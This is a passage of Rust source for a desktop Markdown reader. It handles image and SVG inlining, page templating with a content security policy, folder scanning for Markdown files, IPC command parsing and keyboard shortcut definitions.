                .is_some_and(|e| e.eq_ignore_ascii_case("svg"));
            vlog!("    is_svg={}", is_svg);
            if is_svg {
                match rasterize_svg_to_png_data_uri(&abs_path) {
                    Ok(png_data_uri) => {
                        vlog!("    → SVG rasterized to PNG ({} bytes)", png_data_uri.len());
                        return re_src
                            .replace(full_tag, format!("src=\"{png_data_uri}\"").as_str())
                            .to_string();
                    }
                    Err(e) => {
                        vlog!("    → SVG rasterization FAILED: {}", e);
                    }
                }
                // Fallback: embed SVG as data URI (scripts won't execute in <img> context)
                match file_to_data_uri(&abs_path) {
                    Ok(data_uri) => {
                        vlog!("    → SVG embedded as data URI ({} bytes)", data_uri.len());
                        return re_src
                            .replace(full_tag, format!("src=\"{data_uri}\"").as_str())
                            .to_string();
                    }
                    Err(e) => {
                        vlog!("    → SVG file_to_data_uri FAILED: {}", e);
                    }
                }
                vlog!("    → SVG: all attempts failed, keeping original tag");
                return full_tag.to_string();
            }
            // For non-SVG images, use base64 data URI
            match file_to_data_uri(&abs_path) {
                Ok(data_uri) => {
                    vlog!("    → embedded as data URI ({} bytes)", data_uri.len());
                    return re_src
                        .replace(full_tag, format!("src=\"{data_uri}\"").as_str())
                        .to_string();
                }
                Err(e) => {
                    vlog!("    → file_to_data_uri FAILED: {}", e);
                }
            }
        } else {
            vlog!("    → file NOT FOUND");
        }
        full_tag.to_string()
    })
    .to_string()
}

/// Undo the HTML escaping comrak applies inside attribute values, so the URL
/// handed to the fetcher is the one the author wrote. Only the characters
/// comrak actually escapes are handled: an image URL with a query string
/// (`?a=1&b=2`) reaches the HTML as `&amp;` and would otherwise 404.
fn unescape_url_entities(src: &str) -> String {
    src.replace("&amp;", "&")
        .replace("&quot;", "\"")
        .replace("&#39;", "'")
}

/// Decode percent-encoded URL path components as UTF-8 (e.g. %C3%A9 -> é).
fn percent_decode(s: &str) -> String {
    crate::core::links::percent_decode(s)
}

/// Convert a local file to a base64 data URI string.
const MAX_IMAGE_FILE_SIZE: u64 = 100 * 1024 * 1024; // 100 MB

fn file_to_data_uri(path: &std::path::Path) -> Result<String, Box<dyn std::error::Error>> {
    use base64::Engine;
    let metadata = std::fs::metadata(path)?;
    if metadata.len() > MAX_IMAGE_FILE_SIZE {
        return Err(format!(
            "image file too large ({} bytes, max {})",
            metadata.len(),
            MAX_IMAGE_FILE_SIZE
        )
        .into());
    }
    let ext = path.extension().and_then(|e| e.to_str()).unwrap_or("");
    let mime = match ext.to_lowercase().as_str() {
        "png" => "image/png",
        "jpg" | "jpeg" => "image/jpeg",
        "gif" => "image/gif",
        "webp" => "image/webp",
        "svg" => "image/svg+xml",
        "bmp" => "image/bmp",
        "ico" => "image/x-icon",
        _ => "application/octet-stream",
    };
    let data = std::fs::read(path)?;
    let b64 = base64::engine::general_purpose::STANDARD.encode(&data);
    Ok(format!("data:{mime};base64,{b64}"))
}

/// Mermaid.js embedded at compile time — only injected when the Rust renderer fails.
const MERMAID_JS: &str = include_str!("../../assets/mermaid.min.js");

/// Highlight.js embedded at compile time — only injected when code blocks are present.
const HIGHLIGHT_JS: &str = include_str!("../../assets/highlight.min.js");

/// KDL language definition for highlight.js — registered as 'kdl'.
const HIGHLIGHT_KDL: &str = include_str!("../../assets/kdl.highlight.js");

/// The reader page template, stylesheet and UI script. Kept as files rather
/// than format strings so the page can be edited without counting braces.
const PAGE_TEMPLATE: &str = include_str!("../../assets/page.html");
const READER_CSS: &str = include_str!("../../assets/reader.css");
const READER_JS: &str = include_str!("../../assets/reader.js");

/// The tab strip, present only in the window: an exported document is a single
/// self-contained file and has no tabs to switch between.
const TAB_BAR_HTML: &str = r#"<nav class="tabbar" id="tabbar" aria-label="打开的文档"><div class="tab-scroll" id="tabList" role="tablist"></div></nav>"#;

/// GitHub light/dark syntax highlight themes combined with prefers-color-scheme media queries.
const HIGHLIGHT_CSS: &str = concat!(
    "pre code.hljs{display:block;overflow-x:auto;padding:1em}code.hljs{padding:3px 5px}",
    "@media (prefers-color-scheme:light){",
    ".hljs{color:#24292e;background:#fff}",
    ".hljs-doctag,.hljs-keyword,.hljs-meta .hljs-keyword,.hljs-template-tag,.hljs-template-variable,.hljs-type,.hljs-variable.language_{color:#d73a49}",
    ".hljs-title,.hljs-title.class_,.hljs-title.class_.inherited__,.hljs-title.function_{color:#6f42c1}",
    ".hljs-attr,.hljs-attribute,.hljs-literal,.hljs-meta,.hljs-number,.hljs-operator,.hljs-selector-attr,.hljs-selector-class,.hljs-selector-id,.hljs-variable{color:#005cc5}",
    ".hljs-meta .hljs-string,.hljs-regexp,.hljs-string{color:#032f62}",
    ".hljs-built_in,.hljs-symbol{color:#e36209}",
    ".hljs-code,.hljs-comment,.hljs-formula{color:#6a737d}",
    ".hljs-name,.hljs-quote,.hljs-selector-pseudo,.hljs-selector-tag{color:#22863a}",
    ".hljs-subst{color:#24292e}",
    ".hljs-section{color:#005cc5;font-weight:700}",
    ".hljs-bullet{color:#735c0f}",
    ".hljs-emphasis{color:#24292e;font-style:italic}",
    ".hljs-strong{color:#24292e;font-weight:700}",
    ".hljs-addition{color:#22863a;background-color:#f0fff4}",
    ".hljs-deletion{color:#b31d28;background-color:#ffeef0}",
    "}",
    "@media (prefers-color-scheme:dark){",
    ".hljs{color:#c9d1d9;background:#0d1117}",
    ".hljs-doctag,.hljs-keyword,.hljs-meta .hljs-keyword,.hljs-template-tag,.hljs-template-variable,.hljs-type,.hljs-variable.language_{color:#ff7b72}",
    ".hljs-title,.hljs-title.class_,.hljs-title.class_.inherited__,.hljs-title.function_{color:#d2a8ff}",
    ".hljs-attr,.hljs-attribute,.hljs-literal,.hljs-meta,.hljs-number,.hljs-operator,.hljs-selector-attr,.hljs-selector-class,.hljs-selector-id,.hljs-variable{color:#79c0ff}",
    ".hljs-meta .hljs-string,.hljs-regexp,.hljs-string{color:#a5d6ff}",
    ".hljs-built_in,.hljs-symbol{color:#ffa657}",
    ".hljs-code,.hljs-comment,.hljs-formula{color:#8b949e}",
    ".hljs-name,.hljs-quote,.hljs-selector-pseudo,.hljs-selector-tag{color:#7ee787}",
    ".hljs-subst{color:#c9d1d9}",
    ".hljs-section{color:#1f6feb;font-weight:700}",
    ".hljs-bullet{color:#f2cc60}",
    ".hljs-emphasis{color:#c9d1d9;font-style:italic}",
    ".hljs-strong{color:#c9d1d9;font-weight:700}",
    ".hljs-addition{color:#aff5b4;background-color:#033a16}",
    ".hljs-deletion{color:#ffdcd7;background-color:#67060c}",
    "}",
    // KDL-specific overrides (higher specificity via .language-kdl, no !important needed)
    // Node names: bold red
    ".language-kdl .hljs-title,.language-kdl .function_{color:#cc0000;font-weight:bold}",
    // Property keys: purple italic (distinct from values)
    ".language-kdl .hljs-attr{color:#6f42c1;font-style:italic}",
    // Attribute values: light blue
    ".language-kdl .hljs-string,.language-kdl .hljs-number,.language-kdl .hljs-literal{color:#0969da}",
    "@media (prefers-color-scheme:dark){",
    ".language-kdl .hljs-title,.language-kdl .function_{color:#f87171}",
    ".language-kdl .hljs-attr{color:#d2a8ff;font-style:italic}",
    ".language-kdl .hljs-string,.language-kdl .hljs-number,.language-kdl .hljs-literal{color:#79c0ff}",
    "}"
);

/// Rasterize an SVG file to PNG and return as a base64 data URI.
/// This is safer than inlining SVG because SVG can contain scripts, links, and styles
/// that would execute in the page context and cause unwanted navigation/requests.
/// Returns Err if the file is not a valid SVG (e.g., an HTML page saved with .svg extension).
fn rasterize_svg_to_png_data_uri(
    path: &std::path::Path,
) -> Result<String, Box<dyn std::error::Error>> {
    use base64::Engine;

    let svg_data = std::fs::read_to_string(path)?;

    // Reject files that aren't actually SVG (e.g. HTML pages saved with .svg extension)
    let trimmed = svg_data.trim_start();
    if (!trimmed.starts_with('<')
        || trimmed.starts_with("<!DOCTYPE html")
        || trimmed.starts_with("<html"))
        && !trimmed.contains("<svg")
    {
        return Err("File is not a valid SVG (possibly an HTML page)".into());
    }

    // Max pixel dimension to avoid memory issues
    const MAX_DIM: f32 = 8192.0;

    // Reuse font database across calls
    // Shared, so the resolver that refuses an SVG's own file
    // references is the one every rasteriser uses.
    let options = crate::core::svg::options();
    let tree = usvg::Tree::from_str(&svg_data, &options)?;
    let size = tree.size();
    let svg_w = size.width();
    let svg_h = size.height();

    if svg_w <= 0.0 || svg_h <= 0.0 {
        return Err("SVG has zero dimensions".into());
    }

    // Scale 2x for retina, but cap at MAX_DIM
    let ideal_scale = 2.0_f32;
    let max_scale_w = MAX_DIM / svg_w;
    let max_scale_h = MAX_DIM / svg_h;
    let scale = ideal_scale.min(max_scale_w).min(max_scale_h);

    let width = (svg_w * scale) as u32;
    let height = (svg_h * scale) as u32;

    if width == 0 || height == 0 {
        return Err("SVG dimensions too small after scaling".into());
    }

    let mut pixmap = tiny_skia::Pixmap::new(width, height).ok_or("Failed to create pixmap")?;
    let transform = tiny_skia::Transform::from_scale(scale, scale);
    resvg::render(&tree, transform, &mut pixmap.as_mut());

    let png_data = pixmap.encode_png()?;
    let b64 = base64::engine::general_purpose::STANDARD.encode(&png_data);
    Ok(format!("data:image/png;base64,{b64}"))
}

fn build_html(body: &str, toc_entries: &[toc::TocEntry]) -> String {
    build_html_with_theme(body, toc_entries, crate::core::theme())
}

/// The page itself, with the colour scheme passed in rather than read from the
/// process.
///
/// Split from [`build_html`] so a test can ask for a scheme instead of setting
/// the global one, which the whole suite shares.
fn build_html_with_theme(
    body: &str,
    toc_entries: &[toc::TocEntry],
    theme: crate::core::Theme,
) -> String {
    build_page(body, toc_entries, theme, false)
}

/// The page, optionally allowed to connect back to the origin serving it.
fn build_page(
    body: &str,
    toc_entries: &[toc::TocEntry],
    theme: crate::core::Theme,
    allow_connect: bool,
) -> String {
    build_page_for(body, toc_entries, theme, allow_connect, None, false, None)
}

const MAX_FOLDER_FILES: usize = 2000;
const MAX_FOLDER_DEPTH: usize = 6;
const SKIP_FOLDER_NAMES: &[&str] = &[
    ".git",
    ".hg",
    ".svn",
    ".cache",
    ".next",
    ".venv",
    "venv",
    "node_modules",
    "target",
    "dist",
    "build",
    "vendor",
];

#[derive(Debug, Clone)]
struct FileEntry {
    path: PathBuf,
    /// Path relative to the folder root, always with `/` separators.
    rel: String,
    name: String,
    dir: String,
}

/// A directory of Markdown files shown in the sidebar. A file opened on its
/// own still gets one of these for its siblings; a directory opened explicitly
/// is scanned recursively.
#[derive(Debug, Clone)]
struct FolderContext {
    root: PathBuf,
    recursive: bool,
    explicit: bool,
    label: String,
    files: Vec<FileEntry>,
}

impl FolderContext {
    fn from_root(root: &Path, recursive: bool, explicit: bool) -> Self {
        let root = std::fs::canonicalize(root).unwrap_or_else(|_| root.to_path_buf());
        let label = root.file_name().map_or_else(
            || root.display().to_string(),
            |n| n.to_string_lossy().into_owned(),
        );
        let files = scan_markdown_files(&root, recursive);
        Self {
            root,
            recursive,
            explicit,
            label,
            files,
        }
    }

    fn for_file(file: &Path) -> Self {
        let root = file.parent().unwrap_or_else(|| Path::new("."));
        Self::from_root(root, false, false)
    }

    fn refresh(&mut self) {
        self.files = scan_markdown_files(&self.root, self.recursive);
    }

    fn contains(&self, path: &Path) -> bool {
        path.starts_with(&self.root)
    }

    fn first_markdown(&self) -> Option<&Path> {
        for preferred in ["README.md", "readme.md", "index.md", "README.markdown"] {
            if let Some(entry) = self.files.iter().find(|entry| entry.rel == preferred) {
                return Some(&entry.path);
            }
        }
        self.files.first().map(|entry| entry.path.as_path())
    }

    fn default_view(&self) -> &'static str {
        if self.explicit && self.files.len() > 1 {
            "files"
        } else {
            "outline"
        }
    }
}

fn is_markdown_extension(path: &Path) -> bool {
    path.extension()
        .and_then(|ext| ext.to_str())
        .is_some_and(|ext| {
            ext.eq_ignore_ascii_case("md")
                || ext.eq_ignore_ascii_case("markdown")
                || ext.eq_ignore_ascii_case("mdown")
        })
}

fn scan_markdown_files(root: &Path, recursive: bool) -> Vec<FileEntry> {
    let mut files = Vec::new();
    collect_markdown_files(root, root, recursive, 0, &mut files);
    files.sort_by(|a, b| a.rel.to_lowercase().cmp(&b.rel.to_lowercase()));
    files
}

fn collect_markdown_files(
    root: &Path,
    dir: &Path,
    recursive: bool,
    depth: usize,
    files: &mut Vec<FileEntry>,
) {
    if files.len() >= MAX_FOLDER_FILES {
        return;
    }
    let Ok(read) = std::fs::read_dir(dir) else {
        return;
    };
    let mut entries: Vec<_> = read.filter_map(Result::ok).collect();
    entries.sort_by_key(|entry| entry.file_name().to_string_lossy().to_lowercase());
    for entry in entries {
        if files.len() >= MAX_FOLDER_FILES {
            return;
        }
        let Ok(file_type) = entry.file_type() else {
            continue;
        };
        if file_type.is_symlink() {
            continue;
        }
        let name = entry.file_name().to_string_lossy().into_owned();
        if name.starts_with('.') {
            continue;
        }
        let path = entry.path();
        if file_type.is_dir() {
            if recursive
                && depth < MAX_FOLDER_DEPTH
                && !SKIP_FOLDER_NAMES.contains(&name.to_ascii_lowercase().as_str())
            {
                collect_markdown_files(root, &path, recursive, depth + 1, files);
            }
            continue;
        }
        if !file_type.is_file() || !is_markdown_extension(&path) {
            continue;
        }
        let rel = path
            .strip_prefix(root)
            .unwrap_or(&path)
            .to_string_lossy()
            .replace('\\', "/");
        let name = path
            .file_stem()
            .map_or_else(|| rel.clone(), |stem| stem.to_string_lossy().into_owned());
        let dir = Path::new(&rel)
            .parent()
            .map_or_else(String::new, |parent| parent.to_string_lossy().into_owned());
        let dir = if dir.is_empty() { ".".to_string() } else { dir };
        files.push(FileEntry {
            path,
            rel,
            name,
            dir,
        });
    }
}

#[derive(Debug, Clone)]
struct FileMeta {
    path: String,
    rel: String,
    name: String,
    dir: String,
}

#[derive(Debug, Clone)]
struct FolderMeta {
    label: String,
    path: String,
    default_view: String,
    files: Vec<FileMeta>,
}

/// Everything the chrome needs to describe the document on screen.
#[derive(Debug, Clone)]
struct PageInfo {
    file_name: String,
    dir: String,
    path: String,
    /// The document's path on disk, unshortened: tabs are keyed by it.
    file_path: String,
    title: String,
    chars: usize,
    minutes: usize,
    folder: Option<FolderMeta>,
}

impl PageInfo {
    fn new(path: Option<&Path>, plain: &str, folder: Option<&FolderContext>) -> Self {
        let chars = plain.chars().filter(|c| !c.is_whitespace()).count();
        let minutes = if chars == 0 {
            0
        } else {
            chars.div_ceil(450).max(1)
        };
        let (file_name, dir, path, file_path) = path.map_or_else(
            || {
                (
                    "Markdown".to_string(),
                    "本地文档".to_string(),
                    "Markdown".to_string(),
                    String::new(),
                )
            },
            |file| {
                let name = file.file_name().map_or_else(
                    || file.display().to_string(),
                    |n| n.to_string_lossy().into_owned(),
                );
                let parent = file.parent().unwrap_or_else(|| Path::new(""));
                let dir = shorten_home(parent);
                let full = file.to_string_lossy().into_owned();
                (name, dir, shorten_home(file), full)
            },
        );
        let title = file_name
            .rsplit_once('.')
            .map(|(stem, _)| stem)
            .filter(|stem| !stem.is_empty())
            .unwrap_or(&file_name)
            .to_string();
        let folder = folder.map(|folder| FolderMeta {
            label: folder.label.clone(),
            path: shorten_home(&folder.root),
            default_view: folder.default_view().to_string(),
            files: folder
                .files
                .iter()
                .map(|file| FileMeta {
                    path: file.path.to_string_lossy().into_owned(),
                    rel: file.rel.clone(),
                    name: file.name.clone(),
                    dir: file.dir.clone(),
                })
                .collect(),
        });
        Self {
            file_name,
            dir,
            path,
            file_path,
            title,
            chars,
            minutes,
            folder,
        }
    }

    fn chars_label(&self) -> String {
        format!("{} 字符", group_digits(self.chars))
    }

    fn read_label(&self) -> String {
        if self.minutes == 0 {
            "短读".to_string()
        } else {
            format!("约 {} 分钟", self.minutes)
        }
    }

    fn meta_value(&self) -> serde_json::Value {
        let folder = self.folder.as_ref().map(|folder| {
            serde_json::json!({
                "label": folder.label,
                "path": folder.path,
                "defaultView": folder.default_view,
                "files": folder.files.iter().map(|file| serde_json::json!({
                    "path": file.path,
                    "rel": file.rel,
                    "name": file.name,
                    "dir": file.dir,
                })).collect::<Vec<_>>(),
            })
        });
        serde_json::json!({
            "fileName": self.file_name,
            "dir": self.dir,
            "path": self.path,
            "filePath": self.file_path,
            "title": self.title,
            "charsLabel": self.chars_label(),
            "readLabel": self.read_label(),
            "folder": folder,
        })
    }

    fn meta_json(&self) -> String {
        self.meta_value().to_string()
    }
}

/// Replace `$HOME` with `~` so a path is readable without being long.
fn shorten_home(path: &Path) -> String {
    let text = path.to_string_lossy();
    if let Ok(home) = std::env::var("HOME") {
        if !home.is_empty() {
            if text == home {
                return "~".to_string();
            }
            if let Some(rest) = text.strip_prefix(&format!("{home}/")) {
                return format!("~/{rest}");
            }
        }
    }
    if text.is_empty() {
        ".".to_string()
    } else {
        text.into_owned()
    }
}

fn escape_attr(text: &str) -> String {
    escape_html(text)
        .replace('"', "&quot;")
        .replace('\'', "&#39;")
}

/// JSON that can sit inside an inline `<script>`: a file name containing
/// `</script>` must not close the element.
fn json_for_inline_script(json: &str) -> String {
    json.replace("</", "<\\/")
}

fn group_digits(value: usize) -> String {
    let digits = value.to_string();
    let mut out = String::with_capacity(digits.len() + digits.len() / 3);
    for (i, ch) in digits.chars().enumerate() {
        if i > 0 && (digits.len() - i) % 3 == 0 {
            out.push(',');
        }
        out.push(ch);
    }
    out
}

/// The article markup, its generated table of contents, and the metadata the
/// chrome shows. Shared by the first page and by every live-reload swap.
struct RenderedContent {
    content: String,
    toc: String,
    toc_count: usize,
    info: PageInfo,
    has_code: bool,
    has_mermaid: bool,
}

fn render_content(
    body: &str,
    toc_entries: &[toc::TocEntry],
    path: Option<&Path>,
    folder: Option<&FolderContext>,
) -> RenderedContent {
    // Every piece of document HTML goes through the sanitiser here, once.
    let body = sanitize_document_html(body);
    let toc = build_toc_html(toc_entries);
    let toc_count = toc.matches("<li class=\"toc-h").count();
    let plain = plain_text_from_html(&body);
    let mut info = PageInfo::new(path, &plain, folder);

    let (hero, rest, title) = split_hero(&body);
    if let Some(title) = title {
        if !title.is_empty() {
            info.title = title;
        }
    }

    let title_html = if hero.is_empty() {
        escape_html(&info.title)
    } else {
        hero
    };
    let hero_id = first_h1_id(&body).unwrap_or_else(|| "top".to_string());
    let chars = info.chars_label();
    let read = info.read_label();
    let file = escape_html(&info.file_name);
    let dir = escape_html(&info.dir);
    let full_path = escape_attr(&info.path);

    let content = format!(
        r#"<div class="doc-body">
<header class="doc-head">
  <div class="doc-kicker"><span class="kick-dot"></span><span>MARKDOWN READER</span><span class="kick-sep">/</span><span class="kick-alt">长文阅读</span></div>
  <h1 id="{hero_id}" class="doc-title">{title_html}</h1>
  <div class="doc-meta"><span class="meta-item">{file}</span><span class="meta-dot"></span><span class="meta-item">{chars}</span><span class="meta-dot"></span><span class="meta-item">{read}</span><span class="meta-dot"></span><span class="meta-item meta-path" title="{full_path}">{dir}</span></div>
</header>
<div class="doc-rule" aria-hidden="true"><span></span><i></i><span></span></div>
<div class="markdown-body">
{rest}
</div>
<footer class="doc-end"><span class="end-mark">◆</span><span>读毕 · END</span><span class="end-rule"></span></footer>
</div>"#
    );

    RenderedContent {
        content,
        toc,
        toc_count,
        info,
        has_code: body.contains("<pre><code"),
        has_mermaid: body.contains(r#"class="mermaid""#),
    }
}

/// Pull the document's first H1 out of the body so it can be the page hero.
/// Returns `(inner_html, rest, plain_title)`.
fn split_hero(body: &str) -> (String, String, Option<String>) {
    static RE: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    let re = RE.get_or_init(|| {
        regex::Regex::new(r#"(?s)^\s*<h1\b([^>]*)>(.*?)</h1>\s*"#).expect("valid hero regex")
    });
    let Some(caps) = re.captures(body) else {
        return (String::new(), body.to_string(), None);
    };
    let whole = caps.get(0).map_or("", |m| m.as_str());
    let inner = caps.get(2).map_or("", |m| m.as_str()).to_string();
    let rest = body.replacen(whole, "", 1);
    let title = plain_text_from_html(&inner);
    (inner, rest, Some(title))
}

fn first_h1_id(body: &str) -> Option<String> {
    static RE: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    let re = RE.get_or_init(|| regex::Regex::new(r#"(?s)<h1\b([^>]*)>"#).expect("valid h1 regex"));
    let caps = re.captures(body)?;
    static ID_RE: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    let id_re =
        ID_RE.get_or_init(|| regex::Regex::new(r#"\bid="([^"]*)""#).expect("valid id regex"));
    let attrs = caps.get(1).map_or("", |m| m.as_str());
    id_re.captures(attrs).map(|c| c[1].to_string())
}

/// Turn rendered HTML into the plain text used for the character count and the
/// search label. Only the tags mdr itself emits are expected; anything else is
/// already sanitised.
fn plain_text_from_html(html: &str) -> String {
    static TAGS: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    let re = TAGS.get_or_init(|| regex::Regex::new(r"<[^>]*>").expect("valid tag regex"));
    let text = re.replace_all(html, " ");
    text.replace("&amp;", "&")
        .replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&#39;", "'")
        .replace("&nbsp;", " ")
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
}

/// Build the whole page. `path` is the document on disk, when there is one.
fn build_page_for(
    body: &str,
    toc_entries: &[toc::TocEntry],
    theme: crate::core::Theme,
    allow_connect: bool,
    path: Option<&Path>,
    async_images: bool,
    folder: Option<&FolderContext>,
) -> String {
    let parts = render_content(body, toc_entries, path, folder);
    let info = &parts.info;

    let theme_attr = match theme {
        crate::core::Theme::Dark => r#" data-theme="dark""#,
        crate::core::Theme::Light => r#" data-theme="light""#,
        crate::core::Theme::Auto => "",
    };

    // Highlight.js is only loaded for documents that contain fenced code. Its
    // stylesheet keeps its own light/dark rules; when a scheme is forced, the
    // same rules are re-emitted under the data attribute so the code block does
    // not keep the system scheme.
    let mut css = String::new();
    if parts.has_code {
        css.push_str(HIGHLIGHT_CSS);
        css.push('\n');
    }
    css.push_str(READER_CSS);
    if parts.has_code && !matches!(theme, crate::core::Theme::Auto) {
        css.push('\n');
        css.push_str(&theme_override_css(HIGHLIGHT_CSS));
    }
    // The code block owns its background; the token colours keep working.
    css.push_str("\n.code-wrap .hljs{background:transparent !important;}\n");

    let highlight_script = if parts.has_code {
        format!(
            r#"<script>{HIGHLIGHT_JS}</script><script>{HIGHLIGHT_KDL}hljs.registerLanguage('kdl',hljsDefineKdl);window.mdrHighlight=function(){{hljs.highlightAll();}};window.mdrHighlight();</script>"#
        )
    } else {
        String::new()
    };
    let mermaid_script = if parts.has_mermaid {
        format!(
            r"<script>{MERMAID_JS}</script>
<script>mermaid.initialize({{ startOnLoad: true, theme: (document.documentElement.getAttribute('data-theme') || ((window.matchMedia && window.matchMedia('(prefers-color-scheme: dark)').matches) ? 'dark' : 'light')) === 'dark' ? 'dark' : 'default' }});</script>"
        )
    } else {
        String::new()
    };
    let default_view = info
        .folder
        .as_ref()
        .map_or("outline", |folder| folder.default_view.as_str());
    let files_active = if default_view == "files" {
        "is-active"
    } else {
        ""
    };
    let outline_active = if default_view == "outline" {
        "is-active"
    } else {
        ""
    };
    let files_hidden = if info.folder.is_some() { "" } else { "hidden" };
    let file_count = info.folder.as_ref().map_or(0, |folder| folder.files.len());
    let folder_name = info
        .folder
        .as_ref()
        .map_or("", |folder| folder.label.as_str());
    let folder_path = info
        .folder
        .as_ref()
        .map_or("", |folder| folder.path.as_str());
    let filter_placeholder = if default_view == "files" {
        "筛选文件"
    } else {
        "筛选标题"
    };

    let connect_src = if allow_connect { "'self'" } else { "'none'" };
    // The window leaves remote images to WebKit, so its CSP has to admit the
    // two schemes an <img> can request. Export keeps `data:` only because it
    // has already inlined every image.
    let img_src = if async_images && !crate::core::offline() {
        "data: https: http:"
    } else {
        "data:"
    };
    let page_title = escape_html(&format!("{} · 行间", info.title));

    PAGE_TEMPLATE
        .replace("{{THEME_ATTR}}", theme_attr)
        .replace("{{CONNECT_SRC}}", connect_src)
        .replace("{{IMG_SRC}}", img_src)
        .replace("{{PAGE_TITLE}}", &page_title)
        .replace("{{TAB_BAR}}", if async_images { TAB_BAR_HTML } else { "" })
        .replace("{{CSS}}", &css)
        .replace("{{FILES_ACTIVE}}", files_active)
        .replace("{{OUTLINE_ACTIVE}}", outline_active)
        .replace("{{FILES_TAB_HIDDEN}}", files_hidden)
        .replace("{{FILE_COUNT}}", &file_count.to_string())
        .replace("{{FOLDER_NAME}}", &escape_html(folder_name))
        .replace("{{FOLDER_PATH}}", &escape_html(folder_path))
        .replace("{{FILTER_PLACEHOLDER}}", filter_placeholder)
        .replace("{{FILE_NAME}}", &escape_html(&info.file_name))
        .replace("{{PATH}}", &escape_attr(&info.path))
        .replace("{{DIR}}", &escape_html(&info.dir))
        .replace("{{TOC_COUNT}}", &parts.toc_count.to_string())
        .replace("{{TOC}}", &parts.toc)
        .replace("{{CHARS}}", &info.chars_label())
        .replace("{{MINUTES}}", &info.minutes.to_string())
        .replace("{{CONTENT}}", &parts.content)
        .replace("{{META_JSON}}", &json_for_inline_script(&info.meta_json()))
        .replace("{{HIGHLIGHT_SCRIPT}}", &highlight_script)
        .replace("{{MERMAID_SCRIPT}}", &mermaid_script)
        .replace("{{SHORTCUTS_HELP}}", &build_shortcuts_help_html())
        .replace("{{READER_JS}}", READER_JS)
        .replace("{{KEYBOARD_JS}}", &keyboard_script())
}

/// The TOC as a flat list of `<li>`, one per heading. Only the headings that
/// organise a document are shown: H4–H6 stay in the page, where they belong.
fn build_toc_html(entries: &[toc::TocEntry]) -> String {
    let mut toc = String::new();
    for entry in entries.iter().filter(|entry| entry.level <= 3) {
        toc.push_str(&format!(
            "<li class=\"toc-h{level}\"><a href=\"#{anchor}\">{text}</a></li>",
            anchor = entry.anchor,
            text = escape_html(&entry.text),
            level = entry.level,
        ));
    }
    toc
}

// --- Navigation -----------------------------------------------------------

#[cfg(test)]
fn has_scheme(url: &str) -> bool {
    crate::core::links::has_scheme(url)
}

/// Decide what to do with a navigation request, given the document on screen.
fn navigation_decision(url: &str, current_doc: &Path) -> NavDecision {
    crate::core::links::navigation_decision(url, current_doc)
}

/// Whether `url` is the engine loading HTML mdr handed it. WebView2 reports
/// `NavigateToString` as a `data:text/html` navigation; only a load mdr asked
/// for may pass that gate, which the one-shot flag records.
fn is_engine_page_load(url: &str) -> bool {
    url.starts_with("data:text/html;charset=utf-8")
}

/// Arm the one-shot exemption for the page mdr is about to load. Only Windows
/// needs it: WebView2 implements `NavigateToString` as a data-URL navigation,
/// while WebKit replaces the markup without a navigation this policy sees.
fn arm_internal_page_load(flag: &AtomicBool) {
    #[cfg(target_os = "windows")]
    flag.store(true, Ordering::SeqCst);
    #[cfg(not(target_os = "windows"))]
    let _ = flag;
}

fn open_in_system_browser(url: &str) {
    crate::core::links::open_in_system_browser(url);
}

// --- Keyboard shortcuts ---------------------------------------------------

/// IPC message the page sends when the user asks to close the window.
/// JavaScript cannot close a wry window on its own, so the request has to
/// travel back to the tao event loop.
const IPC_QUIT: &str = "mdr:quit";
const IPC_OPEN_FOLDER: &str = "mdr:open-folder";

/// Parse a page request. File paths travel as JSON so spaces and non-ASCII
/// characters do not need a bespoke escaping scheme.
fn parse_ipc_command(message: &str) -> Option<IpcCommand> {
    if message == IPC_QUIT {
        return Some(IpcCommand::Quit);
    }
    if message == IPC_OPEN_FOLDER {
        return Some(IpcCommand::OpenFolder);
    }
    let value: serde_json::Value = serde_json::from_str(message).ok()?;
    let command = value.get("cmd").and_then(serde_json::Value::as_str)?;
    let path = value.get("path").and_then(serde_json::Value::as_str)?;
    if path.is_empty() {
        return None;
    }
    let path = PathBuf::from(path);
    match command {
        "open-file" => Some(IpcCommand::OpenFile(path)),
        "open-file-tab" => Some(IpcCommand::OpenFileNewTab(path)),
        "open-file-columns" => {
            let columns = value
                .get("cols")
                .and_then(serde_json::Value::as_u64)
                .unwrap_or(2)
                .clamp(2, 3);
            Some(IpcCommand::OpenFileColumns(
                path,
                u8::try_from(columns).unwrap_or(2),
            ))
        }
        "activate-tab" => Some(IpcCommand::ActivateTab(path)),
        "close-tab" => Some(IpcCommand::CloseTab(path)),
        _ => None,
    }
}

fn notify_script(message: &str) -> String {
    let message = serde_json::to_string(message).unwrap_or_else(|_| "\"\"".to_string());
    format!(
        "(function(){{var m={message};if(window.mdrNotify)window.mdrNotify(m);else console.log(m);}})();"
    )
}

/// Whether an IPC message from the page is a request to close the window.
/// Matched exactly: the page renders untrusted Markdown, so anything but the
/// literal request is ignored.
fn is_quit_request(message: &str) -> bool {
    message == IPC_QUIT
}

/// A keyboard shortcut of the webview backend.
///
/// `bindings` holds canonical tokens matched against the DOM key event:
/// an optional `mod+` prefix (Ctrl on Linux/Windows, Cmd on macOS) followed by
/// either a single character (case-sensitive, so `g` and `G` differ) or a
/// lowercased DOM key name such as `arrowdown`.
struct Shortcut {
    bindings: &'static [&'static str],
    action: &'static str,
    label: &'static str,
    description: &'static str,
    /// Whether the shortcut still fires while the caret is in the search field.
    /// Bare keys must not, or they would be swallowed instead of typed.
    fires_while_typing: bool,
}

const SHORTCUTS: &[Shortcut] = &[
    Shortcut {
        bindings: &["mod+q", "mod+w"],
        action: "quit",
        label: "Ctrl/Cmd + Q",
        description: "关闭窗口",
        fires_while_typing: true,
    },
    Shortcut {
        bindings: &["mod+f"],
        action: "openSearch",
        label: "Ctrl/Cmd + F",
        description: "在文档中查找",
        fires_while_typing: true,
    },
    Shortcut {
        bindings: &["/"],
        action: "focusOutline",
        label: "/",
        description: "筛选左侧目录",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["n"],
        action: "searchNext",
        label: "n",
        description: "下一个搜索结果",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["N"],
        action: "searchPrev",
        label: "N",
        description: "上一个搜索结果",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["escape"],
        action: "closeOverlays",
        label: "Esc",
        description: "关闭搜索、帮助或图片预览",
